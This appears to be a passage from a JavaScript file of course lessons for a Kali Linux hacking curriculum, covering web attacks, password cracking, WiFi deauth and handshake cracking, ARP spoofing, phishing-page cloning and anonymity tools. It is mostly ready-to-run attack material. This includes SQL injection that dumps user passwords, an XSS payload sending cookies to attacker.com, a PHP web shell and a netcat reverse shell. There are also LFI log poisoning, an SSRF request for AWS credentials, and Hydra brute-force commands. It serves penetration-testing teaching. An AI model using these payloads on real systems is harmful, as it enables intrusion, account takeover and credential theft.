    <tr><td><strong>Blind (Boolean-Based)</strong></td><td>Asks True/False questions by observing differences in page response</td><td>Page content changes slightly (HTTP 200 vs 404)</td></tr>
    <tr><td><strong>Blind (Time-Based)</strong></td><td>Forces database to sleep (e.g. <code>SLEEP(5)</code>) if condition is true</td><td>HTTP response delayed by specified seconds</td></tr>
    <tr><td><strong>Out-Of-Band (OOB)</strong></td><td>Forces DB server to make DNS/SMB request to attacker IP (e.g. <code>xp_dirtree</code>)</td><td>Attacker DNS logger receives request</td></tr>
  </tbody>
</table>

<h2>Manual UNION SQLi Step-by-Step</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">sql</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment">-- Step 1: Detect vulnerability</span>
http://target.com/product.php?id=1'
http://target.com/product.php?id=1 AND 1=1 -- -
http://target.com/product.php?id=1 AND 1=2 -- -

<span class="comment">-- Step 2: Determine column count using ORDER BY</span>
http://target.com/product.php?id=1 ORDER BY 1-- -
http://target.com/product.php?id=1 ORDER BY 2-- -
http://target.com/product.php?id=1 ORDER BY 3-- -  <span class="comment">-- Error means 2 columns!</span>

<span class="comment">-- Step 3: Find reflecting columns</span>
http://target.com/product.php?id=-1 UNION SELECT 1,2-- -

<span class="comment">-- Step 4: Extract database version & current user</span>
http://target.com/product.php?id=-1 UNION SELECT version(), user()-- -

<span class="comment">-- Step 5: Enumerate database tables (MySQL information_schema)</span>
http://target.com/product.php?id=-1 UNION SELECT 1, group_concat(table_name) FROM information_schema.tables WHERE table_schema=database()-- -

<span class="comment">-- Step 6: Dump usernames and passwords</span>
http://target.com/product.php?id=-1 UNION SELECT 1, group_concat(username, 0x3a, password) FROM users-- -</pre></div></div>

<h2>Automated SQL Injection with SQLmap</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Scan target URL with batch auto-confirmation</span>
<span class="command">sqlmap -u "http://target.com/item.php?id=1" --batch</span>

<span class="comment"># Dump database names</span>
<span class="command">sqlmap -u "http://target.com/item.php?id=1" --dbs</span>

<span class="comment"># Dump target table data</span>
<span class="command">sqlmap -u "http://target.com/item.php?id=1" -D app_db -T users --dump</span>

<span class="comment"># Test POST request saved from Burp Suite</span>
<span class="command">sqlmap -r req.txt --level=5 --risk=3 --batch</span>

<span class="comment"># Get an interactive OS shell if DBA privileges exist</span>
<span class="command">sqlmap -u "http://target.com/item.php?id=1" --os-shell</span></pre></div></div>

<h2>SQLi Remediation</h2>
<p>Prevent SQL Injection by using <strong>Parameterized Queries (Prepared Statements)</strong> in code:</p>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">php</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment">// SECURE PHP PDO Prepared Statement</span>
$stmt = $pdo->prepare('SELECT * FROM users WHERE id = :id');
$stmt->execute(['id' => $userId]);
$user = $stmt->fetch();</pre></div></div>
`
      },
      {
        id: 'l13-5',
        title: 'Cross-Site Scripting (XSS) & CSRF',
        duration: '22 min',
        difficulty: 'Advanced',
        content: `
<h2>Cross-Site Scripting (XSS)</h2>
<p>XSS allows an attacker to inject client-side JavaScript scripts into web pages viewed by other users. This can lead to cookie theft (session hijacking), keylogging, or website defacement.</p>

<h2>XSS Classification</h2>
<ul>
  <li><strong>Reflected XSS</strong> — Payload is delivered in HTTP request (e.g. search bar) and reflected back immediately in response.</li>
  <li><strong>Stored XSS (Persistent)</strong> — Payload is permanently saved in database (e.g. comment section, profile bio) and executed every time a victim views the page.</li>
  <li><strong>DOM-based XSS</strong> — Vulnerability exists entirely in client-side JavaScript DOM handling (e.g. <code>document.location</code> written directly into <code>innerHTML</code>).</li>
</ul>

<h2>XSS Test Vectors & Bypass Techniques</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">html</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"><!-- Standard Script Tag --></span>
&lt;script&gt;alert(document.cookie)&lt;/script&gt;

<span class="comment"><!-- Image Tag Event Handler (bypasses script tag filters) --></span>
&lt;img src=x onerror=alert('XSS')&gt;

<span class="comment"><!-- SVG Payload --></span>
&lt;svg onload=alert(1)&gt;

<span class="comment"><!-- Body Onload Payload --></span>
&lt;body onload=alert(document.domain)&gt;

<span class="comment"><!-- JavaScript Context Escape --></span>
';alert(1);--

<span class="comment"><!-- Cookie Theft PoC Payload --></span>
&lt;script&gt;
fetch('http://attacker.com/log?cookie=' + encodeURIComponent(document.cookie));
&lt;/script&gt;</pre></div></div>

<h2>Cross-Site Request Forgery (CSRF)</h2>
<p>CSRF tricks an authenticated user's browser into sending unwanted HTTP requests (such as changing an email or transferring funds) to a vulnerable site where the user is currently logged in.</p>

<h2>CSRF PoC Form Exploit</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">html</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"><!-- Attacker hosts this HTML page on attacker.com --></span>
&lt;html&gt;
  &lt;body&gt;
    &lt;form id="csrfForm" action="http://target.com/account/change-email" method="POST"&gt;
      &lt;input type="hidden" name="email" value="hacker@attacker.com" /&gt;
    &lt;/form&gt;
    &lt;script&gt;document.getElementById('csrfForm').submit();&lt;/script&gt;
  &lt;/body&gt;
&lt;/html&gt;</pre></div></div>

<h2>Defenses</h2>
<ul>
  <li><strong>XSS Protection</strong> — Context-aware HTML entity encoding, Content Security Policy (<code>CSP</code>), and sanitization libraries (e.g. DOMPurify).</li>
  <li><strong>CSRF Protection</strong> — Anti-CSRF Tokens (unique, unpredictable tokens validated per request) and setting <code>SameSite=Strict</code> on session cookies.</li>
</ul>
`
      },
      {
        id: 'l13-6',
        title: 'File Inclusion (LFI/RFI) & OS Command Injection',
        duration: '22 min',
        difficulty: 'Advanced',
        content: `
<h2>Local & Remote File Inclusion (LFI / RFI)</h2>
<p>File Inclusion vulnerabilities occur when a web application includes local or remote files dynamically without validating the file path. This frequently leads to sensitive source code disclosure or Remote Code Execution (RCE).</p>

<h2>Local File Inclusion (LFI) Payloads</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">http</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Basic Directory Traversal</span>
http://target.com/index.php?page=../../../../etc/passwd

<span class="comment"># Bypassing double slash or dot-dot-slash filters</span>
http://target.com/index.php?page=....//....//....//etc/passwd

<span class="comment"># URL Encoded directory traversal</span>
http://target.com/index.php?page=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd

<span class="comment"># PHP Wrapper for reading source code (Base64 encoded output)</span>
http://target.com/index.php?page=php://filter/convert.base64-encode/resource=config.php</pre></div></div>

<h2>LFI to RCE via Apache Log Poisoning</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># 1. Send HTTP request containing PHP code in User-Agent header</span>
<span class="command">curl -A "&lt;?php system(\$_GET['cmd']); ?&gt;" http://target.com/</span>

<span class="comment"># 2. Access the poisoned Apache access log via LFI to execute commands</span>
http://target.com/index.php?page=/var/log/apache2/access.log&cmd=id</pre></div></div>

<h2>OS Command Injection</h2>
<p>Command injection occurs when user input is passed directly to a system shell command execution function (like PHP <code>system()</code>, <code>exec()</code>, or Python <code>os.system()</code>).</p>

<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Command concatenation operators: ; | & && || backticks</span>
http://target.com/ping.php?host=127.0.0.1;whoami
http://target.com/ping.php?host=127.0.0.1|id
http://target.com/ping.php?host=127.0.0.1$(whoami)

<span class="comment"># Bypassing space filters using $IFS environment variable</span>
http://target.com/ping.php?host=127.0.0.1;cat$IFS/etc/passwd</pre></div></div>
`
      },
      {
        id: 'l13-7',
        title: 'Unrestricted File Upload & Web Shells',
        duration: '20 min',
        difficulty: 'Advanced',
        content: `
<h2>Unrestricted File Upload Vulnerabilities</h2>
<p>Allowing users to upload files to a web server without strict validation is one of the highest risk vulnerabilities. If an attacker uploads an executable file (like a <code>.php</code> or <code>.aspx</code> script), they can execute arbitrary server-side code.</p>

<h2>File Upload Bypass Techniques</h2>
<table class="command-table">
  <thead><tr><th>Restriction Type</th><th>Bypass Method</th><th>Example Payload</th></tr></thead>
  <tbody>
    <tr><td>Extension Blacklist</td><td>Use alternative extensions</td><td><code>.phtml</code>, <code>.php5</code>, <code>.phar</code>, <code>.inc</code></td></tr>
    <tr><td>Case Sensitivity Filter</td><td>Mixed case extension</td><td><code>shell.PhP</code>, <code>shell.pHp</code></td></tr>
    <tr><td>Content-Type Header Check</td><td>Change header in Burp Suite</td><td>Set <code>Content-Type: image/jpeg</code></td></tr>
    <tr><td>Magic Bytes Validation</td><td>Prepend image header bytes</td><td>Add <code>GIF89a;</code> at top of file</td></tr>
    <tr><td>Trailing Dot / Space</td><td>Windows file system trick</td><td><code>shell.php.</code> or <code>shell.php%20</code></td></tr>
    <tr><td>Null Byte Injection</td><td>Bypass older PHP extensions</td><td><code>shell.php%00.jpg</code></td></tr>
  </tbody>
</table>

<h2>Deploying Kali Web Shells</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">php</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment">/* One-Liner PHP Web Shell */</span>
&lt;?php if(isset($_REQUEST['cmd'])){ system($_REQUEST['cmd']); } ?&gt;

<span class="comment">/* Usage in URL after upload */</span>
http://target.com/uploads/shell.php?cmd=id
http://target.com/uploads/shell.php?cmd=nc+10.10.14.50+4444+-e+/bin/bash</pre></div></div>

<h2>Weevely — Stealth Web Shell Manager</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Generate an obfuscated PHP web shell password protected</span>
<span class="command">weevely generate mypassword123 agent.php</span>

<span class="comment"># Upload agent.php to target server, then connect interactively</span>
<span class="command">weevely http://target.com/uploads/agent.php mypassword123</span>
<span class="output">weevely> whoami
www-data</span></pre></div></div>
`
      },
      {
        id: 'l13-8',
        title: 'Broken Authentication, IDOR & SSRF',
        duration: '22 min',
        difficulty: 'Advanced',
        content: `
<h2>Insecure Direct Object References (IDOR)</h2>
<p>IDOR occurs when an application exposes a reference to an internal implementation object (such as a user ID, account number, or file name) in a parameter without checking if the logged-in user has authorization to access it.</p>

<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">http</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Original request for User A (User ID 1005)</span>
GET /api/v1/profile?user_id=1005 HTTP/1.1

<span class="comment"># IDOR Attack: Change user_id parameter to view User B's profile</span>
GET /api/v1/profile?user_id=1004 HTTP/1.1</pre></div></div>

<h2>Server-Side Request Forgery (SSRF)</h2>
<p>SSRF allows an attacker to induce the server-side application to make HTTP requests to an arbitrary domain chosen by the attacker — frequently used to attack internal services behind firewalls or extract Cloud Metadata credentials.</p>

<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">http</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Vulnerable feature: Fetch image from URL</span>
POST /load-avatar HTTP/1.1
Host: target.com

url=http://169.254.169.254/latest/meta-data/iam/security-credentials/admin-role

<span class="comment"># Result: AWS IAM secret access keys returned in response!</span></pre></div></div>

<h2>JWT Token Security Testing</h2>
<ul>
  <li><strong>Algorithm "None" Attack</strong> — Modify JWT header to <code>{"alg": "none"}</code>, strip signature, and access admin routes.</li>
  <li><strong>Secret Brute Forcing</strong> — Use Hashcat or <code>jwt_tool</code> to crack weak HMAC secret keys: <code>hashcat -m 16500 jwt.txt rockyou.txt</code>.</li>
</ul>

<div class="info-box tip">
  <span class="icon">💡</span>
  <div class="content">
    <div class="title">Web App Security Master Summary</div>
    <div class="text">Always combine manual testing in Burp Suite Repeater with automated fuzzing. Test parameter limits, error responses, authentication mechanisms, and authorization boundaries systematically.</div>
  </div>
</div>
`
      }
    ]
  },

  // ─── MODULE 14 ────────────────────────────────────────
  {
    id: 'm14',
    number: 14,
    title: 'Password Attacks & Wireless Hacking',
    desc: 'Crack passwords with industry-standard tools and learn wireless network attack techniques.',
    icon: '🔑',
    lessons: [
      {
        id: 'l14-1',
        title: 'Password Cracking Tools',
        duration: '16 min',
        difficulty: 'Advanced',
        content: `
<h2>Password Attack Types</h2>
<ul>
  <li><strong>Brute Force</strong> — Try every possible combination</li>
  <li><strong>Dictionary Attack</strong> — Try words from a wordlist</li>
  <li><strong>Hybrid Attack</strong> — Combine dictionary words with rules (append numbers, symbols)</li>
  <li><strong>Rainbow Tables</strong> — Pre-computed hash lookups</li>
  <li><strong>Credential Stuffing</strong> — Reuse leaked credentials</li>
</ul>

<h2>John the Ripper</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Crack Linux password hashes</span>
<span class="command">sudo unshadow /etc/passwd /etc/shadow > hashes.txt</span>
<span class="command">john hashes.txt</span>

<span class="comment"># Crack with a specific wordlist</span>
<span class="command">john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt</span>

<span class="comment"># Crack a specific hash type</span>
<span class="command">john --format=raw-md5 --wordlist=rockyou.txt md5hashes.txt</span>

<span class="comment"># Show cracked passwords</span>
<span class="command">john --show hashes.txt</span>

<span class="comment"># Use rules for mutations</span>
<span class="command">john --wordlist=rockyou.txt --rules hashes.txt</span>

<span class="comment"># Crack ZIP file password</span>
<span class="command">zip2john protected.zip > zip_hash.txt</span>
<span class="command">john --wordlist=rockyou.txt zip_hash.txt</span>

<span class="comment"># Crack SSH key passphrase</span>
<span class="command">ssh2john id_rsa > ssh_hash.txt</span>
<span class="command">john --wordlist=rockyou.txt ssh_hash.txt</span></pre></div></div>

<h2>Hashcat — GPU-Accelerated Cracking</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Crack MD5 hash with dictionary</span>
<span class="command">hashcat -m 0 -a 0 hash.txt /usr/share/wordlists/rockyou.txt</span>

<span class="comment"># Crack SHA256</span>
<span class="command">hashcat -m 1400 -a 0 hash.txt rockyou.txt</span>

<span class="comment"># Crack NTLM (Windows) hashes</span>
<span class="command">hashcat -m 1000 -a 0 ntlm_hashes.txt rockyou.txt</span>

<span class="comment"># Brute force (all 6-char combos)</span>
<span class="command">hashcat -m 0 -a 3 hash.txt ?a?a?a?a?a?a</span>

<span class="comment"># Common hash mode numbers:</span>
<span class="output">0     = MD5</span>
<span class="output">100   = SHA1</span>
<span class="output">1400  = SHA256</span>
<span class="output">1000  = NTLM</span>
<span class="output">1800  = sha512crypt (Linux)</span>
<span class="output">3200  = bcrypt</span>
<span class="output">2500  = WPA/WPA2</span></pre></div></div>

<h2>Hydra — Online Brute Force</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Brute force SSH login</span>
<span class="command">hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://192.168.1.100</span>

<span class="comment"># Brute force FTP</span>
<span class="command">hydra -l admin -P rockyou.txt ftp://192.168.1.100</span>

<span class="comment"># Brute force HTTP login form</span>
<span class="command">hydra -l admin -P rockyou.txt 192.168.1.100 http-post-form "/login:username=^USER^&password=^PASS^:Invalid"</span>

<span class="comment"># Use a username list</span>
<span class="command">hydra -L users.txt -P passwords.txt ssh://192.168.1.100</span>

<span class="comment"># Set number of threads</span>
<span class="command">hydra -l admin -P rockyou.txt -t 4 ssh://192.168.1.100</span>

<span class="comment"># Brute force RDP</span>
<span class="command">hydra -l administrator -P rockyou.txt rdp://192.168.1.100</span></pre></div></div>

<h2>Important Wordlists</h2>
<table class="command-table">
  <thead><tr><th>Wordlist</th><th>Location</th><th>Description</th></tr></thead>
  <tbody>
    <tr><td>RockYou</td><td><code>/usr/share/wordlists/rockyou.txt</code></td><td>14M+ real passwords from a data breach</td></tr>
    <tr><td>Dirb Common</td><td><code>/usr/share/wordlists/dirb/common.txt</code></td><td>Common web directory names</td></tr>
    <tr><td>SecLists</td><td><code>/usr/share/seclists/</code></td><td>Comprehensive collection of wordlists</td></tr>
  </tbody>
</table>

<div class="info-box note">
  <span class="icon">📘</span>
  <div class="content">
    <div class="title">Note</div>
    <div class="text">The rockyou.txt wordlist comes compressed in Kali. Extract it first: <code>sudo gzip -d /usr/share/wordlists/rockyou.txt.gz</code></div>
  </div>
</div>
`
      },
      {
        id: 'l14-2',
        title: 'Wireless Network Attacks',
        duration: '18 min',
        difficulty: 'Advanced',
        content: `
<h2>Wireless Hacking Fundamentals</h2>
<p>Wireless security testing involves capturing and cracking WiFi passwords, performing deauthentication attacks, and analyzing wireless traffic. You need a wireless adapter that supports <strong>monitor mode</strong> and <strong>packet injection</strong>.</p>

<div class="info-box warning">
  <span class="icon">⚠️</span>
  <div class="content">
    <div class="title">Hardware Required</div>
    <div class="text">Built-in laptop WiFi adapters usually don't support monitor mode in VMs. Get a compatible USB adapter like <strong>Alfa AWUS036ACH</strong> or <strong>TP-Link TL-WN722N v1</strong>.</div>
  </div>
</div>

<h2>Aircrack-ng Suite</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Step 1: Check your wireless interface</span>
<span class="command">iwconfig</span>
<span class="command">airmon-ng</span>

<span class="comment"># Step 2: Kill interfering processes</span>
<span class="command">sudo airmon-ng check kill</span>

<span class="comment"># Step 3: Enable monitor mode</span>
<span class="command">sudo airmon-ng start wlan0</span>
<span class="comment"># Interface becomes wlan0mon</span>

<span class="comment"># Step 4: Scan for nearby networks</span>
<span class="command">sudo airodump-ng wlan0mon</span>

<span class="comment"># Step 5: Target a specific network and capture handshake</span>
<span class="command">sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w capture wlan0mon</span>
<span class="comment"># -c = channel, --bssid = target MAC, -w = output file</span>

<span class="comment"># Step 6: Force a client to reconnect (deauth attack)</span>
<span class="command">sudo aireplay-ng -0 5 -a AA:BB:CC:DD:EE:FF wlan0mon</span>
<span class="comment"># -0 = deauth, 5 = number of deauth packets</span>

<span class="comment"># Step 7: Crack the captured handshake</span>
<span class="command">sudo aircrack-ng -w /usr/share/wordlists/rockyou.txt capture-01.cap</span>

<span class="comment"># Step 8: Stop monitor mode when done</span>
<span class="command">sudo airmon-ng stop wlan0mon</span>

<span class="comment"># Restore network services</span>
<span class="command">sudo systemctl restart NetworkManager</span></pre></div></div>

<h2>Aircrack-ng Tool Suite</h2>
<table class="command-table">
  <thead><tr><th>Tool</th><th>Purpose</th></tr></thead>
  <tbody>
    <tr><td><code>airmon-ng</code></td><td>Enable/disable monitor mode</td></tr>
    <tr><td><code>airodump-ng</code></td><td>Capture wireless packets & detect networks</td></tr>
    <tr><td><code>aireplay-ng</code></td><td>Inject packets (deauth, fake auth)</td></tr>
    <tr><td><code>aircrack-ng</code></td><td>Crack WEP/WPA keys from captures</td></tr>
    <tr><td><code>airbase-ng</code></td><td>Create fake access points (Evil Twin)</td></tr>
    <tr><td><code>airdecap-ng</code></td><td>Decrypt captured wireless traffic</td></tr>
  </tbody>
</table>
`
      }
    ]
  },

  // ─── MODULE 15 ────────────────────────────────────────
  {
    id: 'm15',
    number: 15,
    title: 'Advanced Topics',
    desc: 'Network sniffing, social engineering, anonymity, post-exploitation, and covering tracks.',
    icon: '🎓',
    lessons: [
      {
        id: 'l15-1',
        title: 'Sniffing & Spoofing',
        duration: '14 min',
        difficulty: 'Advanced',
        content: `
<h2>Network Sniffing</h2>
<p>Sniffing involves capturing and analyzing network traffic. This is essential for understanding protocols, finding credentials sent in cleartext, and analyzing attack traffic.</p>

<h2>Wireshark</h2>
<p>Wireshark is the world's most popular network protocol analyzer. It captures packets in real-time and provides deep inspection of hundreds of protocols.</p>

<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Launch Wireshark</span>
<span class="command">sudo wireshark</span>

<span class="comment"># Common Wireshark Display Filters:</span>
<span class="output">http                          # Show HTTP traffic only</span>
<span class="output">tcp.port == 80                # Traffic on port 80</span>
<span class="output">ip.addr == 192.168.1.100      # Traffic to/from IP</span>
<span class="output">dns                           # DNS queries</span>
<span class="output">http.request.method == "POST" # HTTP POST requests</span>
<span class="output">ftp                           # FTP traffic (cleartext!)</span>
<span class="output">tcp contains "password"       # TCP with "password" string</span>
<span class="output">!(arp or dns or icmp)         # Exclude common noise</span></pre></div></div>

<h2>tcpdump — Command-line Packet Capture</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Capture all traffic on an interface</span>
<span class="command">sudo tcpdump -i eth0</span>

<span class="comment"># Capture with verbose output</span>
<span class="command">sudo tcpdump -i eth0 -v</span>

<span class="comment"># Capture only TCP traffic on port 80</span>
<span class="command">sudo tcpdump -i eth0 tcp port 80</span>

<span class="comment"># Capture and save to file (for Wireshark analysis)</span>
<span class="command">sudo tcpdump -i eth0 -w capture.pcap</span>

<span class="comment"># Read a saved capture file</span>
<span class="command">tcpdump -r capture.pcap</span>

<span class="comment"># Capture traffic from a specific host</span>
<span class="command">sudo tcpdump -i eth0 host 192.168.1.100</span>

<span class="comment"># Show ASCII content of packets</span>
<span class="command">sudo tcpdump -i eth0 -A port 80</span>

<span class="comment"># Show packets in hex and ASCII</span>
<span class="command">sudo tcpdump -i eth0 -XX port 21</span></pre></div></div>

<h2>ARP Spoofing</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Enable IP forwarding (to relay traffic)</span>
<span class="command">echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward</span>

<span class="comment"># ARP Spoof using arpspoof</span>
<span class="comment"># Tell the victim that you are the gateway</span>
<span class="command">sudo arpspoof -i eth0 -t 192.168.1.100 192.168.1.1</span>
<span class="comment"># Tell the gateway that you are the victim</span>
<span class="command">sudo arpspoof -i eth0 -t 192.168.1.1 192.168.1.100</span>

<span class="comment"># Using Ettercap (graphical)</span>
<span class="command">sudo ettercap -G</span>

<span class="comment"># Using Bettercap (modern alternative)</span>
<span class="command">sudo bettercap -iface eth0</span>
<span class="output">» net.probe on</span>
<span class="output">» net.sniff on</span>
<span class="output">» arp.spoof on</span></pre></div></div>
`
      },
      {
        id: 'l15-2',
        title: 'Social Engineering',
        duration: '10 min',
        difficulty: 'Advanced',
        content: `
<h2>Social Engineering Toolkit (SET)</h2>
<p>Social engineering targets the human element — the weakest link in security. The Social Engineering Toolkit (SET) automates many social engineering attack vectors.</p>

<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Launch SET</span>
<span class="command">sudo setoolkit</span>

<span class="comment"># Main Menu Options:</span>
<span class="output">1) Social-Engineering Attacks</span>
<span class="output">2) Penetration Testing (Fast-Track)</span>
<span class="output">3) Third Party Modules</span>

<span class="comment"># Social-Engineering Attack Vectors:</span>
<span class="output">1) Spear-Phishing Attack Vectors</span>
<span class="output">2) Website Attack Vectors</span>
<span class="output">3) Infectious Media Generator</span>
<span class="output">4) Create a Payload and Listener</span>
<span class="output">5) Mass Mailer Attack</span>

<span class="comment"># Credential Harvesting (clone a login page):</span>
<span class="output">1) Social-Engineering Attacks</span>
<span class="output">2) Website Attack Vectors</span>
<span class="output">3) Credential Harvester Attack Method</span>
<span class="output">2) Site Cloner</span>
<span class="output">Enter the URL to clone: https://target-login.com</span></pre></div></div>

<h2>Common Social Engineering Techniques</h2>
<table class="command-table">
  <thead><tr><th>Technique</th><th>Description</th></tr></thead>
  <tbody>
    <tr><td><strong>Phishing</strong></td><td>Fake emails/websites to steal credentials</td></tr>
    <tr><td><strong>Spear Phishing</strong></td><td>Targeted phishing against specific individuals</td></tr>
    <tr><td><strong>Vishing</strong></td><td>Voice phishing over phone calls</td></tr>
    <tr><td><strong>Pretexting</strong></td><td>Creating a fabricated scenario to gain trust</td></tr>
    <tr><td><strong>Baiting</strong></td><td>Leaving infected USB drives for victims to find</td></tr>
    <tr><td><strong>Tailgating</strong></td><td>Following authorized people into restricted areas</td></tr>
    <tr><td><strong>Watering Hole</strong></td><td>Infecting websites the target frequently visits</td></tr>
  </tbody>
</table>
`
      },
      {
        id: 'l15-3',
        title: 'Anonymity & Privacy',
        duration: '12 min',
        difficulty: 'Advanced',
        content: `
<h2>Staying Anonymous</h2>
<p>Anonymity is crucial for both attackers and defenders. Understanding how to hide your identity helps you protect yourself and understand how threat actors operate.</p>

<h2>Tor Network</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Install and start Tor</span>
<span class="command">sudo apt install tor -y</span>
<span class="command">sudo systemctl start tor</span>

<span class="comment"># Verify Tor is running (default SOCKS proxy on 9050)</span>
<span class="command">ss -tlnp | grep 9050</span>

<span class="comment"># Route curl traffic through Tor</span>
<span class="command">curl --socks5-hostname 127.0.0.1:9050 https://check.torproject.org</span>

<span class="comment"># Check your Tor IP</span>
<span class="command">curl --socks5-hostname 127.0.0.1:9050 https://ifconfig.me</span></pre></div></div>

<h2>ProxyChains</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Configure ProxyChains</span>
<span class="command">sudo nano /etc/proxychains4.conf</span>

<span class="comment"># Add at the bottom:</span>
<span class="output">socks5 127.0.0.1 9050</span>

<span class="comment"># Route any command through ProxyChains (→ Tor)</span>
<span class="command">proxychains4 nmap -sT -Pn 192.168.1.100</span>
<span class="command">proxychains4 firefox</span>
<span class="command">proxychains4 curl https://ifconfig.me</span></pre></div></div>

<h2>MAC Address Spoofing</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># View current MAC address</span>
<span class="command">ip link show eth0</span>

<span class="comment"># Change MAC address using macchanger</span>
<span class="command">sudo ip link set eth0 down</span>
<span class="command">sudo macchanger -r eth0</span>         <span class="comment"># Random MAC</span>
<span class="command">sudo macchanger -m AA:BB:CC:DD:EE:FF eth0</span>  <span class="comment"># Specific MAC</span>
<span class="command">sudo ip link set eth0 up</span>

<span class="comment"># Restore original MAC</span>
<span class="command">sudo macchanger -p eth0</span></pre></div></div>

<h2>VPN Setup</h2>
